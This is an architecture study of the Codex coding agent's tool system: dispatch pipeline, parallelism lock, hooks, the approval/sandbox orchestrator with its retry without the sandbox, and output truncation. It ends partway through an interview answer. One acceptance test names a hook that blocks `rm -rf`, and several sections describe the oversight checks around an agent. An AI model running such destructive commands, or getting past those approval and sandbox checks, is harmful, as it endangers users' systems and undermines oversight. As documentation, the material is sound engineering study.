# 05 — The Tool System: specs, routing, dispatch, parallelism, output shaping

> Scope: how Codex tells the model which tools exist, how a streamed `function_call` becomes
> a running handler, how calls run in parallel, and how results (truncated) go back into
> history. Shell/PTY execution and `apply_patch` are in
> [06-shell-exec-and-apply-patch.md](06-shell-exec-and-apply-patch.md); OS sandboxes are in
> [07-sandboxing.md](07-sandboxing.md); approval policy, execpolicy rules, Guardian and hooks are in
> [08-approvals-execpolicy-guardian.md](08-approvals-execpolicy-guardian.md).
>
> All paths are relative to the repo root. Line numbers come from the `learning-path` branch
> (commit `35f04c93ba`) and will drift.

---

## TL;DR

- **One trait, one spec.** Every tool is a `ToolExecutor` (`codex-rs/tools/src/tool_executor.rs:119`) that returns
  both its model-facing `ToolSpec` *and* its `handle()` implementation, so the advertised schema and the code
  that runs it cannot drift apart. A per-turn `ToolRouter` is built from a `ToolRegistry` that is filtered by
  features, model capabilities, permission policy and "exposure" (direct / deferred-via-search / code-mode-only / hidden).
- **Tools start while the model is still streaming.** As soon as an `output_item.done` with a `function_call`
  arrives, `handle_output_item_done` (`codex-rs/core/src/stream_events_utils.rs:356`) spawns a Tokio task;
  futures go into a `FuturesOrdered`, so results are **recorded in call order** even though they **run concurrently**.
- **Parallelism is a reader/writer lock.** The request always sets `parallel_tool_calls: true`; the client decides.
  Tools that declare `supports_parallel_tool_calls()` take a *read* lock, all others take the *write* lock
  (`codex-rs/core/src/tools/parallel.rs:347-359`). `exec_command` is parallel; `apply_patch` and `update_plan` are exclusive.
- **Dispatch is a pipeline:** lookup → payload-kind check → environment resolution → **PreToolUse hooks** (can block
  or rewrite input) → optional native/Guardian review → handler → **PostToolUse hooks** (can block or replace the
  result) (`codex-rs/core/src/tools/registry.rs:801-1183`). Side-effecting tools then go through the
  `ToolOrchestrator` (approval → sandbox → run → maybe escalate-and-retry).
- **Errors are data.** Almost every failure becomes a `function_call_output` with `success: false` that the model can
  read and recover from; only `FunctionCallError::Fatal` aborts the turn. Output is middle-truncated by a
  per-model token budget (10k tokens for every bundled model) twice: once by the tool, once when recorded into history.

---

## Mental model

```mermaid
flowchart TD
    subgraph Build["Per step: build the tool plan"]
      CFG["Config + features + ModelInfo + permission profile"] --> REG["ToolRegistry<br/>spec_plan.rs::build_tool_router"]
      REG -->|"exposure filter"| SPECS["model_visible_specs<br/>function / custom(grammar) / namespace / web_search / tool_search"]
      REG --> ROUTER["ToolRouter"]
    end

    SPECS -->|"tools: [...] parallel_tool_calls: true"| API["(Responses API stream)"]
    API -->|"output_item.done: function_call / custom_tool_call"| HOID["handle_output_item_done"]
    HOID -->|"router.build_tool_call"| TC["ToolCall{name, call_id, payload}"]
    TC -->|"tokio::spawn"| RT["ToolCallRuntime.handle_tool_call"]
    RT -->|"RwLock read if parallel-safe, else write"| DISP["ToolRegistry.dispatch_any_with_state"]
    DISP --> PRE["PreToolUse hooks<br/>block / rewrite"]
    PRE --> REV["native review / Guardian<br/>(optional)"]
    REV --> H["handler.handle"]
    H -->|"side effects"| ORCH["ToolOrchestrator<br/>approval -> sandbox -> run -> retry"]
    H --> POST["PostToolUse hooks<br/>block / feedback"]
    POST --> OUT["ToolOutput.to_response_item<br/>(truncate to model budget)"]
    OUT --> FO["FuturesOrdered<br/>(in call order)"]
    FO -->|"drain_in_flight -> record_step_items<br/>(history truncation again)"| HIST["(conversation history)"]
    HIST -->|"needs_follow_up = true"| API
```

Key invariant: **every `call_id` the model emitted gets exactly one output item** — a real result, an error string,
an "aborted" stub, or a hook-block message. The Responses API rejects a follow-up request that leaves a call
unanswered, so this invariant is load-bearing.

---

## Code walkthrough

### 1. The tool contract: `ToolExecutor`, `ToolSpec`, `ToolPayload`, `ToolOutput`

The shared crate `codex-rs/tools` defines the contract that both built-in and extension tools implement.

`codex-rs/tools/src/tool_executor.rs:119-158`:

```rust
pub trait ToolExecutor<Input: ToolInput = BorrowedToolCall>: Send + Sync {
    /// The concrete tool name handled by this runtime instance.
    fn tool_name(&self) -> ToolName;
    fn spec(&self) -> ToolSpec;
    /// The preferred exposure before the host applies step-specific policy.
    fn exposure(&self) -> ToolExposure { ToolExposure::Direct }
    fn search_info(&self) -> Option<ToolSearchInfo> { ... }
    fn supports_parallel_tool_calls(&self) -> bool { false }
    ...
    fn handle<'a>(&'a self, invocation: Input::Call<'a>) -> ToolExecutorFuture<'a>;
}
```

Why: the doc comment says it plainly — "Implementations keep the model-visible spec tied to the executable runtime."
The most common bug in hand-rolled agents is a JSON schema that says one thing while the handler parses another.
Co-locating them (and testing spec snapshots, e.g. `codex-rs/core/src/tools/handlers/shell_spec_tests.rs`) removes that class of bug.
Note the conservative default: **a tool is not parallel-safe unless it opts in.**

`ToolSpec` (`codex-rs/tools/src/tool_spec.rs:21-55`) mirrors the OpenAI Responses API tool union:

| Variant | Who executes | Example |
|---|---|---|
| `Function(ResponsesApiTool)` | client (Codex) | `exec_command`, `write_stdin`, `update_plan`, `view_image` |
| `Freeform(FreeformTool)` (`"type": "custom"`) | client; model output constrained by a **Lark grammar** | `apply_patch` |
| `Namespace` | client; groups tools (MCP servers, `permissions`, `collaboration`) | `mcp__server__tool` |
| `ToolSearch { execution: "client" }` | client-side BM25 search over deferred tools (`handlers/tool_search.rs:17`) | `tool_search` |
| `WebSearch {..}` | **server-side** (hosted by OpenAI) | `web_search` |

The payload the handler receives is just three shapes (`codex-rs/tools/src/tool_payload.rs:7-11`):

```rust
pub enum ToolPayload {
    Function { arguments: String },          // raw JSON string from the model
    ToolSearch { arguments: SearchToolCallParams },
    Custom { input: String },                // freeform text, e.g. a patch
}
```

Arguments are kept as a **raw string** until the handler parses them (`parse_arguments`), so a malformed JSON
from the model becomes a `RespondToModel` error the model can fix, not a crash in the router.

Errors (`codex-rs/tools/src/function_call_error.rs:5-16`):

```rust
pub enum FunctionCallError {
    RespondToModel(String),         // normal: shown to the model as the tool output
    FailedBeforeExecution(String),  // prep failed; nothing ran
    Blocked(String),                // stopped (hook/cancel) before the action ran
    Fatal(String),                  // aborts the turn
}
```

The distinction between "nothing ran" and "ran and failed" matters for lifecycle events, hooks and telemetry
(`registry.rs:1097-1107` maps them to `ToolCallOutcome::{Blocked, Failed{handler_executed}}`).

### 2. Building the per-turn plan: registry → router → model-visible specs

`build_tool_router` (`codex-rs/core/src/tools/spec_plan.rs:164`) assembles a fresh `ToolRegistry` for each step.
It intersects the session tool policy with any host restriction (`spec_plan.rs:180-193`), then adds sources.

`spec_plan.rs:1433-1463` (`add_core_tool_sources`) shows a security-relevant early return:

```rust
// The startup ceiling applies to the thread and every selected environment.
if context.tool_policy.require_managed_sandbox
    && (!matches!(context.turn_context.permission_profile(), PermissionProfile::Managed { .. })
        || context.environments.turn_environments().any(|environment| {
            !matches!(environment.permission_profile(), PermissionProfile::Managed { .. })
        }))
{
    return;   // no shell, no apply_patch, no MCP resources, no collab tools
}
add_shell_tools(context, registry);
add_mcp_resource_tools(context, registry);
add_core_utility_tools(context, registry, id_only_context);
add_collaboration_tools(context, registry);
```

i.e. if an admin requires a managed sandbox and this environment is not managed, **the dangerous tools are never
advertised** — the cheapest possible enforcement: the model cannot call what it cannot see (and dispatch would reject an unknown name anyway).

`add_shell_tools` (`spec_plan.rs:1511-1546`) decides between the resumable PTY tool pair and a one-shot variant:

```rust
if features.enabled(Feature::UnifiedExec) {
    registry.add(ExecCommandHandler::new(options));
    registry.add(WriteStdinHandler);
} else {
    // Managed requirements are the only configuration path that can keep
    // unified exec disabled. Preserve command execution without exposing a
    // resumable process or write_stdin authority prohibited by policy.
    registry.add(ExecCommandHandler::one_shot(options));
}
```

`apply_patch` is only registered when the model says it wants it (`spec_plan.rs:1794`:
`if context.model_info.apply_patch_tool_type.is_some()`), i.e. **tool availability is a property of the model
catalog** (`codex-rs/models-manager/models.json`; every bundled model currently has `shell_type: shell_command`,
`apply_patch_tool_type: freeform`, `truncation_policy: tokens/10000`, `supports_parallel_tool_calls: true`).

**Exposure** (`codex-rs/tools/src/tool_executor.rs:51-80`) decides *where* a registered tool shows up:

- `Direct` — in the initial `tools` array.
- `Deferred` / `DeferredModelOnly` — hidden until the model calls `tool_search` (BM25 over names/descriptions).
  This is how Codex scales to hundreds of MCP tools without blowing the prompt (and the prompt cache).
- `CodeModeOnly` — callable only from inside the JS "code mode" runtime.
- `Hidden` — dispatchable but never advertised (and never parallel: `registry.rs:792-795`).

`build_model_visible_specs` (`spec_plan.rs:843-898`) walks the registry, keeps directly-visible tools, appends
hosted specs (web search) and merges MCP tools into namespaces. Hosted web search is only emitted when the provider
supports it (`spec_plan.rs:936-967`, `codex-rs/core/src/tools/hosted_spec.rs:14-31`): `Cached` →
`external_web_access: false`, `Live` → `true`. Codex never runs the search itself; the model provider does.

Finally the request (`codex-rs/core/src/client.rs:1463-1470`):

```rust
let request = ResponsesApiRequest {
    model: model_info.slug.clone(),
    input,
    tools,
    tool_choice: "auto".to_string(),
    parallel_tool_calls: prompt.parallel_tool_calls && !model_info.use_responses_lite,
    reasoning: Some(reasoning),
    store: false,
    stream: true,
    ...
```

`store: false` means the full history (including all prior tool outputs) is re-sent every turn — which is exactly why
output truncation (section 6) is so important.

### 3. From stream event to `ToolCall`

`handle_output_item_done` (`codex-rs/core/src/stream_events_utils.rs:356-427`) runs for every completed output item:

```rust
match ctx.step_context.tool_router.build_tool_call(item.clone()) {
    // The model emitted a tool call; log it, persist the item immediately, and queue the tool execution.
    Ok(Some(call)) => {
        ...
        record_completed_response_item(ctx.sess.as_ref(), ctx.step_context.as_ref(), &item).await;
        let cancellation_token = ctx.cancellation_token.child_token();
        let runtime = ctx.tool_runtime.clone();
        let dispatch = |allowed: bool| -> InFlightFuture<'static> {
            if allowed && !cancellation_token.is_cancelled() {
                Box::pin(runtime.handle_tool_call(call, cancellation_token))
            } else {
                let output = ToolCallRuntime::aborted_before_dispatch(&call);
                Box::pin(std::future::ready(Ok(output.into_response(false))))
            }
        };
        ...
        output.needs_follow_up = true;
    }
    Ok(None) => { /* assistant message / reasoning */ }
```

Three things to notice:

1. The **call item is persisted to history before execution** — so if Codex crashes mid-tool, the rollout still
   shows what the model asked for (an auditable record of intent, independent of whether the tool finished).
2. Each call gets a **child cancellation token** — interrupting the turn (Esc / Ctrl-C) cancels all running tools.
3. `needs_follow_up = true` is what keeps the agent loop going: a turn ends only when a model response contains no tool calls.

`ToolRouter::build_tool_call` (`codex-rs/core/src/tools/router.rs:302-402`) normalizes the three wire shapes
(`FunctionCall`, `CustomToolCall`, client `ToolSearchCall`) into one `ToolCall { tool_name, call_id, payload }`.
It also tolerates the model using a stale namespace for a tool (`router.rs:317-335`) — a pragmatic fix for
"the model remembered the tool under an old name from an earlier step".

### 4. Concurrency: spawn, ordered collection, RW lock

In the sampling loop (`codex-rs/core/src/session/turn.rs:3483` creates `FuturesOrdered::new()`), each
`tool_future` is pushed as soon as it is produced (`turn.rs:3809-3811`). After the stream ends,
`drain_in_flight` (`turn.rs:3318-3342`) awaits them **in order** and records each output:

```rust
while let Some(res) = in_flight.next().await {
    match res {
        Ok(envelope) => {
            ...
            sess.record_step_items(step_context, vec![envelope], tool_cancellation).await;
        }
        Err(err) => error_or_panic(format!("in-flight tool future failed during drain: {err}")),
    }
}
```

But the actual work starts *immediately*, because `handle_tool_call_with_source` wraps the dispatch in
`tokio::spawn` (`codex-rs/core/src/tools/parallel.rs:325`). There is an integration test pinning this behavior:
`shell_tools_start_before_response_completed_when_stream_delayed` (`codex-rs/core/tests/suite/tool_parallelism.rs:266`).

Admission control (`parallel.rs:346-363`):

```rust
let admission_started = Instant::now();
let guard = if supports_parallel {
    Either::Left(lock.read().instrument(trace_span!("tool_dispatch.parallel_lock")).await)
} else {
    Either::Right(lock.write().instrument(trace_span!("tool_dispatch.exclusive_lock")).await)
};
(guard, admission_started)
}
.or_cancel_tool(&invocation_cancellation_token)
.await?;
```

Why a `RwLock<()>` rather than a semaphore or a dependency graph? It gives the one guarantee that matters for
coding agents with almost no code: **many read-ish/independent calls overlap, but a mutating call like
`apply_patch` never interleaves with anything**. It is per-`ToolCallRuntime` (per sampling request), so it does not
serialize across turns. Note that `exec_command` is marked parallel even though shell commands *can* mutate the repo —
the design accepts that risk because the model typically emits parallel shell calls for reads (`rg`, `cat`, `ls`),
and serializing every shell would kill latency.

Cancellation (`parallel.rs:439-461`): on cancel, if the handler declares `finishes_on_cancellation()` the runtime
waits for it to publish its own terminal item; otherwise it aborts the task and synthesizes
`ToolAbort::User(secs)` → an "aborted by user" output, so the `call_id` still gets an answer.

Failures become model-visible outputs (`parallel.rs:514-540`):

```rust
fn failure_response(call: ToolCall, err: FunctionCallError) -> ResponseInputItem {
    let message = err.to_string();
    ...
    _ => ResponseInputItem::FunctionCallOutput {
        call_id,
        output: FunctionCallOutputPayload {
            body: FunctionCallOutputBody::Text(message),
            success: Some(false),
        },
    },
```

and only `Fatal` escapes as a turn error (`parallel.rs:174`).

### 5. The dispatch pipeline in `ToolRegistry::dispatch_any_with_state`

`codex-rs/core/src/tools/registry.rs:801-1183` is the heart of the tool system. In order:

1. **Count & trace** the call (`registry.rs:827-844`).
2. **Unknown tool** → `RespondToModel("unsupported call: ...")` (`registry.rs:845-866`). The model hallucinated a tool;
   tell it, don't crash.
3. **Payload kind mismatch** → `Fatal` (`registry.rs:879-895`); this is a programming error, not model error.
4. **Environment resolution** (`registry.rs:927-934`): which executor (local, remote exec-server) the call targets.
5. **PreToolUse hooks** (`registry.rs:935-962`, implementation `registry.rs:1240-1284`). A hook can return
   `Blocked(reason)` → the model receives the reason; or `Continue { updated_input }` → the payload is replaced
   (`invocation.payload = updated`) and the step is marked as "hook rewritten".
6. **Native review** for tools that require it (`registry.rs:999-1003`), i.e. an LLM reviewer (Guardian; see doc 08).
7. **Start-denial check** after all the waiting (`registry.rs:1005-1043`): if the budget ran out or the rollout
   stopped while hooks/Guardian were thinking, return "aborted before handler start".
8. **Run the handler** through telemetry (`registry.rs:1067-1083` → `handle_any_tool` at `registry.rs:1199-1232`).
9. **PostToolUse hooks** (`registry.rs:1117-1168`):

```rust
if let Some(outcome) = post_tool_use_outcome {
    if outcome.should_block {
        let message = outcome.feedback_message.unwrap_or_else(|| {
            "PostToolUse hook blocked the tool result".to_string()
        });
        let err = FunctionCallError::RespondToModel(message);
        dispatch_trace.record_failed(&err);
        return Err(err);
    }
    if let Some(feedback_message) = outcome.feedback_message {
        result.result = Box::new(PostToolUseFeedbackOutput {
            original: result.result,
            model_visible: FunctionToolOutput::from_text(feedback_message, None),
        });
    }
}
```

The comment at `registry.rs:1096` is a nice precision: *"A PostToolUse block rejects the result, not the
already-completed tool execution."* Post-hooks cannot undo side effects — they can only change what the model sees.

The per-tool extension points live on `CoreToolRuntime` (`registry.rs:78-203`): `pre_tool_use_payload`,
`with_updated_hook_input`, `post_tool_use_payload`, `environments_for_input`, `finishes_on_cancellation`,
`matches_kind`, `telemetry_tags`... — a classic "template method" where the registry owns the order of
operations and tools fill in hooks.

### 6. Side-effecting tools: the `ToolOrchestrator`

Handlers that touch the world (`exec_command`, `apply_patch`) don't call the sandbox directly. They build a
request and hand a `ToolRuntime` to `ToolOrchestrator::run` (`codex-rs/core/src/tools/orchestrator.rs:112-563`).
The traits (`codex-rs/core/src/tools/sandboxing.rs:349-423`):

```rust
pub(crate) trait Approvable<Req> {
    fn sandbox_permissions(&self, _req: &Req) -> SandboxPermissions { SandboxPermissions::UseDefault }
    fn exec_approval_requirement(&self, _req: &Req) -> Option<ExecApprovalRequirement> { None }
    fn wants_no_sandbox_approval(&self, policy: AskForApproval) -> bool { ... }
    fn approval_action(&self, req: &Req, call_id: &str) -> std::io::Result<ApprovalAction>;
}
pub(crate) trait Sandboxable {
    fn sandbox_preference(&self) -> SandboxablePreference;
    fn escalate_on_failure(&self) -> bool { true }
}
pub(crate) trait ToolRuntime<Req, Out>: Approvable<Req> + Sandboxable {
    ...
    async fn run(&mut self, req: &Req, attempt: &SandboxAttempt<'_>, ctx: &ToolCtx) -> Result<Out, ToolError>;
}
```

The orchestrator's algorithm (comments in the source literally number the steps):

1. **Approval** (`orchestrator.rs:127-208`): compute `ExecApprovalRequirement` (`sandboxing.rs:168-189`:
   `Skip{bypass_sandbox}`, `NeedsApproval`, `NeedsHumanApproval`, `Forbidden`). `Forbidden` returns immediately;
   `Skip` logs a config decision; otherwise `session.request_approval(...)` (user, Guardian or hook decides).
2. **First attempt under the selected sandbox** (`orchestrator.rs:210-355`): choose `SandboxSelection::Platform`
   (Seatbelt/Landlock+bwrap/Windows token) or `Explicit(None)` if approved to bypass; call `tool.run(attempt)`.
3. **On `SandboxErr::Denied`** (`orchestrator.rs:365-513`): if the tool allows escalation and the approval policy
   permits asking, request approval *again* with `retry_reason = "command failed; retry without sandbox?"`
   (`orchestrator.rs:578-582`), then
4. **Second attempt without the sandbox** (`orchestrator.rs:515-548`).

The default requirement is a small function worth memorizing (`sandboxing.rs:212-247`):

```rust
let needs_approval = match policy {
    AskForApproval::Never => false,
    AskForApproval::OnRequest | AskForApproval::Granular(_) => matches!(
        file_system_sandbox_policy.kind, FileSystemSandboxKind::Restricted),
    AskForApproval::UnlessTrusted => true,
};
```

Detailed treatment of approvals and escalation lives in doc 08; sandbox mechanics in doc 07. The tool-system
point is architectural: **one orchestrator gives every side-effecting tool identical approval/sandbox/retry
semantics**, so adding a new dangerous tool means implementing four small trait methods, not re-implementing policy.

### 7. Shaping output for the model

Two layers of truncation protect the context window.

**Layer 1 — per tool, at render time.** `ExecCommandToolOutput::response_text`
(`codex-rs/core/src/tools/context.rs:628-653`) renders a header + body and shrinks the body until header+body
fit the serialized budget:

```rust
fn response_text(&self) -> String {
    let header = self.response_header();
    let output_budget = with_serialization_allowance(self.truncation_policy)
        .byte_budget()
        .saturating_sub(header.len().saturating_add(1));
    let mut policy = self.model_output_policy();
    let mut output = self.truncated_output_with_policy(policy);
    // History applies this same serialization budget to the complete response.
    // Reserve room for metadata, warning headers, and the truncation marker so
    // it does not truncate an already-truncated output a second time.
    while output.len() > output_budget && policy.byte_budget() > 0 {
        ...
        output = self.truncated_output_with_policy(policy);
    }
    format!("{header}\n{output}")
}
```

The header (`context.rs:602-626`) is structured metadata the model learns to rely on:

```
Chunk ID: 8f3a…
Wall time: 10.0021 seconds
Process running with session ID 3        <- or: Process exited with code 0
Original token count: 48211
Output:
…
```

`model_output_policy` (`context.rs:584-591`) takes the **smaller** of the model's catalog policy and the
`max_output_tokens` the model asked for — the model can ask for less, never more.

**Layer 2 — when recorded into history.** `record_item_with_metadata`
(`codex-rs/core/src/context_manager/history.rs:911-921`) re-applies `truncate_function_output_payload` to every
`FunctionCallOutput`/`CustomToolCallOutput` with a 20% serialization allowance
(`codex-rs/utils/output-truncation/src/lib.rs:50-52`), unless the tool already declared its own override. This
catches tools (e.g. MCP) that don't self-truncate.

**How truncation works** (`codex-rs/utils/output-truncation/src/lib.rs:54-95`, `codex-rs/utils/string/src/truncate.rs`):
tokens are approximated as `bytes / 4` (`truncate.rs:6`), and truncation keeps the **head and the tail** and drops
the middle with a marker like `…1234 tokens truncated…` (`truncate.rs:28-53`); the formatted variant prepends
`Warning: truncated output (original token count: N)\nTotal output lines: M`. Middle-truncation is deliberate: the
head contains the command echo / first errors, and the tail contains the final error, summary line, or exit status —
the two places a developer would look.

The legacy formatter `format_exec_output_for_model` (`codex-rs/core/src/tools/mod.rs:108-133`) shows the older shape
(`Exit code`, `Wall time`, `Total output lines`, `Output:`) and prepends `command timed out after N milliseconds`
for timeouts (`mod.rs:146-156`).

### 8. Small tools worth knowing

- **`update_plan`** (`codex-rs/core/src/tools/handlers/plan.rs`): parses `{explanation?, plan:[{step,status}]}`, emits
  `EventMsg::PlanUpdate` for the UI and returns the constant `"Plan updated"`. The tool has **no effect on
  the world**; its value is (a) forcing the model to externalize a checklist that stays in its context, and
  (b) giving the UI a progress view. It is rejected in Plan mode.
- **`view_image`** (`codex-rs/core/src/tools/handlers/view_image.rs:132-220`): resolves the path against the env cwd,
  reads through the **sandboxed filesystem abstraction** (`fs.read_file(..., Some(&sandbox))`), validates/decodes
  the image, returns it as a data URL content item. It is parallel-safe.
- **`tool_search`** (`handlers/tool_search.rs`): BM25 (`bm25` crate) over deferred tool metadata; results are returned
  as `ToolSearchOutput` and the found tools become callable in subsequent steps.
- **`web_search`**: hosted (see section 2).
- **File search**: `codex-rs/file-search` (`ignore` walker + `nucleo` fuzzy matcher) powers the TUI `@`-mention
  popup and the app-server `fuzzyFileSearch` — it is **not** a model tool. The model searches with `rg` via
  `exec_command` (the system prompt nudges it to). That is a notable contrast with Claude Code, which ships
  dedicated `Grep`/`Glob`/`Read` tools.
- **MCP tools** (`handlers/mcp.rs`) are registered as namespaced functions; MCP outputs are truncated by
  `truncate_mcp_tool_result` (`output-truncation/src/lib.rs:101`).

---

## Design decisions & trade-offs

**1. Model-catalog-driven tool surface.** Which shell tool, whether `apply_patch` is freeform or JSON, the truncation
budget and parallel support are per-model fields. *Pro:* tools are co-designed with model training (GPT-5-codex
models are trained on `apply_patch` and `exec_command`). *Con:* third-party models may not know these tools well;
opencode, by contrast, keeps a model-agnostic tool set (`bash`, `edit`, `read`, `grep`, `glob`) and tweaks prompts per provider.

**2. Freeform/grammar tools vs JSON function tools.** `apply_patch` is a `custom` tool whose output is constrained by
a Lark CFG (`codex-rs/core/assets/tools/apply_patch.lark`). JSON-encoding a multi-hundred-line patch forces the model
to escape every quote and newline — error-prone and token-expensive. Grammar-constrained decoding guarantees the
patch is syntactically valid *at sampling time*. Claude Code takes a different route: structured `Edit`
(`old_string`/`new_string`) in JSON, which is easy for any model but needs escaping and exact matching.

**3. Start tools during streaming + ordered results.** Latency win (a `cat` can finish before the model finishes
emitting the third call) without nondeterministic history order — important for **prompt caching** and reproducible rollouts.

**4. RW lock vs dependency analysis.** A smarter scheduler could analyze which files each call touches. Codex
chose a binary per-tool flag: trivial to reason about, easy to test, and "good enough" because models usually batch
reads. Trade-off: two parallel `exec_command`s that both write the same file can race. Claude Code has a
similar split: read-only tools may run concurrently, mutating tools run serially.

**5. Hooks at the registry, policy at the orchestrator.** Hooks are user-extensible and apply to *every* tool
(including MCP); approval/sandbox only to side-effecting runtimes. Keeping them separate means a hook can't
accidentally weaken the sandbox, and the sandbox doesn't need to know about hooks. The order is important:
PreToolUse runs **before** approval, so a hook can deny a call without the user ever seeing a prompt.

**6. Errors as observations.** Following the ReAct/SWE-agent lesson that agents recover well from informative error
messages, nearly every failure (bad JSON, unknown tool, sandbox denial, patch context mismatch) is returned as text.
SWE-agent's ACI paper makes the same argument: concise, specific feedback (e.g. lint errors after an edit)
dramatically improves recovery. Only invariant violations are `Fatal`.

**7. Truncate in the tool *and* in history.** Defense in depth for context: the tool knows its own structure
(header must survive), history knows the global budget. The explicit loop in `response_text` exists to prevent the
classic double-truncation bug where the history layer truncates an already-truncated output and destroys the header.

**8. Deferred tools + tool_search.** Advertising 300 MCP tools costs tens of thousands of tokens per request and
busts the prompt cache whenever the set changes. Deferring them behind a search tool keeps the prefix stable.
Anthropic's "tool search" and Claude Code's deferred MCP tools apply the same idea.

**Compared with others:**
- *OpenHands*: tools are "actions" (`CmdRunAction`, `FileEditAction`, `IPythonRunCellAction`) executed inside a Docker
  runtime via an action-execution server; the sandbox is the container, not per-command policy.
- *SWE-agent*: an "Agent-Computer Interface" of custom bash commands (`open`, `goto`, `edit` with linting) with
  windowed file viewing — the interface itself is designed to limit output size.
- *Codex*: a small number of very general tools (shell + patch) plus strong per-call policy and sandboxing.

---

## Failure modes & edge cases

| Failure | What Codex does | Where |
|---|---|---|
| Model calls a non-existent tool | `RespondToModel("unsupported call…")`, turn continues | `registry.rs:845-866`, `registry.rs:1394` |
| Model uses stale namespace for a tool | Router retries the alternate namespace if it's a trusted registered tool | `router.rs:317-335` |
| Malformed JSON arguments | Handler's `parse_arguments` returns `RespondToModel` | `handlers/mod.rs` |
| Wrong payload kind (function vs custom) | `Fatal` (bug) | `registry.rs:879-895` |
| User interrupts mid-tool | child token cancelled → abort task → synthetic "aborted" output; handlers with `finishes_on_cancellation` publish their own | `parallel.rs:439-488` |
| Budget/rollout stops while hooks or Guardian wait | Re-checked *after* the wait: "aborted before handler start" | `registry.rs:1005-1043`, `parallel.rs:364-373` |
| PostToolUse hook waits forever | cancellation-aware (`or_cancel_tool`); if a committed tool's post-hook is cancelled, output becomes "aborted by user" | `registry.rs:1123-1137` |
| Gigantic output (e.g. `cat` of a 50MB log) | capture capped at 1 MiB head+tail buffer, then token-truncated to ≤10k tokens | doc 06, `context.rs:628-653` |
| Steered (user typed new input) while a buffered response was settling | the call is not dispatched; an "aborted before dispatch" output is recorded | `stream_events_utils.rs:403-424` |
| Tool spec drift | spec and handler live on the same object; spec snapshot tests | `tool_executor.rs:119`, `*_spec_tests.rs` |
| Two parallel shells mutating the same file | **not prevented** (exec_command is parallel-safe by declaration) | `exec_command.rs:172-174` |

Subtle edge: `apply_patch` can also arrive *via the shell* (`exec_command` with `apply_patch <<'EOF' ...`). The
shell handler intercepts it (`exec_command.rs:234-272`) and routes it through the patch pipeline, so a model that
"forgets" the freeform tool still gets patch-level approval semantics instead of an opaque shell command. Note that
the interception path runs inside the *parallel* exec lock, so it does not get `apply_patch`'s exclusivity.

---

## Replicate it

A minimal but faithful TypeScript design (Python is analogous with `asyncio`).

### Interfaces

```ts
type ToolPayload =
  | { kind: "function"; argumentsJson: string }
  | { kind: "custom"; input: string };

interface ToolSpec { type: "function" | "custom"; name: string; description: string;
                     parameters?: JSONSchema; format?: { type: "grammar"; syntax: "lark"; definition: string } }

class ToolError extends Error {
  constructor(msg: string, public kind: "respond" | "blocked" | "fatal" = "respond") { super(msg); }
}

interface ToolOutput { text: string; success: boolean }

interface Tool {
  name: string;
  spec(): ToolSpec;
  parallelSafe: boolean;                         // default false
  exposure: "direct" | "deferred" | "hidden";
  handle(call: ToolCall, ctx: ToolCtx): Promise<ToolOutput>;
}

interface Hook {                                  // pre/post hooks
  pre?(call: ToolCall): Promise<{ block?: string; rewrite?: ToolPayload }>;
  post?(call: ToolCall, out: ToolOutput): Promise<{ block?: string; feedback?: string }>;
}
```

### Dispatcher with RW-lock admission and ordered results

```ts
class RWLock {            // writer-preferring is fine; use 'async-rwlock' or implement with promises
  read<T>(f: () => Promise<T>): Promise<T>;
  write<T>(f: () => Promise<T>): Promise<T>;
}

async function runTurn(model, history, registry: Map<string, Tool>, hooks: Hook[]) {
  while (true) {
    const lock = new RWLock();                     // per sampling request
    const inFlight: Promise<HistoryItem>[] = [];   // keeps call order
    for await (const item of model.stream({ input: history, tools: visibleSpecs(registry),
                                             parallel_tool_calls: true })) {
      history.push(item);                          // persist the call first
      if (item.type === "function_call" || item.type === "custom_tool_call") {
        const ac = new AbortController();
        inFlight.push(dispatch(item, registry, hooks, lock, ac.signal)); // starts NOW
      }
    }
    if (inFlight.length === 0) return;             // no tool calls => turn done
    for (const p of inFlight) history.push(await p);  // ordered drain
  }
}

async function dispatch(item, registry, hooks, lock, signal): Promise<HistoryItem> {
  const reply = (text: string, success: boolean) =>
    ({ type: `${item.type}_output`, call_id: item.call_id, output: text, success });
  const tool = registry.get(item.name);
  if (!tool) return reply(`unsupported call: ${item.name}`, false);
  let call = toToolCall(item);
  try {
    for (const h of hooks) {
      const r = await h.pre?.(call);
      if (r?.block) return reply(r.block, false);
      if (r?.rewrite) call = { ...call, payload: r.rewrite };
    }
    const run = () => tool.handle(call, { signal });
    let out = await (tool.parallelSafe ? lock.read(run) : lock.write(run));
    for (const h of hooks) {
      const r = await h.post?.(call, out);
      if (r?.block) return reply(r.block, false);
      if (r?.feedback) out = { ...out, text: r.feedback };
    }
    return reply(truncateMiddle(out.text, 10_000 * 4), out.success);
  } catch (e) {
    if (e instanceof ToolError && e.kind === "fatal") throw e;
    if (signal.aborted) return reply("aborted by user", false);
    return reply(String(e.message ?? e), false);
  }
}

function truncateMiddle(s: string, maxBytes: number): string {
  if (Buffer.byteLength(s) <= maxBytes) return s;
  const half = Math.floor(maxBytes / 2);
  const head = s.slice(0, half), tail = s.slice(-half);   // use byte-safe slicing in real code
  const removed = s.length - head.length - tail.length;
  return `Warning: truncated output (original ~${Math.ceil(s.length/4)} tokens)\n` +
         `${head}\n…${removed} chars truncated…\n${tail}`;
}
```

Then put an `Orchestrator` in front of side-effecting handlers (approval → sandbox attempt → on denial ask & retry
unsandboxed) — see docs 06–08 for the pieces.

### Acceptance tests

1. **Invariant:** for a model response with N calls (including an unknown tool and one that throws), history gets
   exactly N outputs with matching `call_id`s, in emission order.
2. **Parallelism:** two `sleep 1` calls on a parallel-safe tool finish in ~1s; two calls on a non-parallel tool take ~2s;
   a non-parallel call never overlaps any other call (record start/end timestamps).
3. **Streaming start:** with a fake stream that delays the second item by 500ms, the first tool's start timestamp
   precedes the stream end (mirrors `shell_tools_start_before_response_completed_when_stream_delayed`).
4. **Cancellation:** aborting during a long call yields an "aborted" output and the child process is gone.
5. **Hooks:** a pre-hook that blocks `rm -rf` prevents execution (assert no side effect) and the model sees the reason;
   a pre-hook rewrite changes the executed command; a post-hook block replaces output but the side effect remains.
6. **Truncation:** a tool returning 1 MB yields ≤ budget bytes, contains the first and last lines and a
   `truncated` marker; re-truncating the result is a no-op (idempotence).
7. **Fatal:** a fatal error aborts the turn; a non-fatal error doesn't.

---

## Interview questions

**Q1. Walk me through what happens between the model emitting a function call and the next model request.**
The streaming client yields `output_item.done`; `handle_output_item_done` converts it via `ToolRouter::build_tool_call`
into a `ToolCall`, records the call item into history, and spawns `ToolCallRuntime::handle_tool_call` on Tokio with a
child cancellation token. That task acquires a read or write lock depending on the tool's parallel flag, then
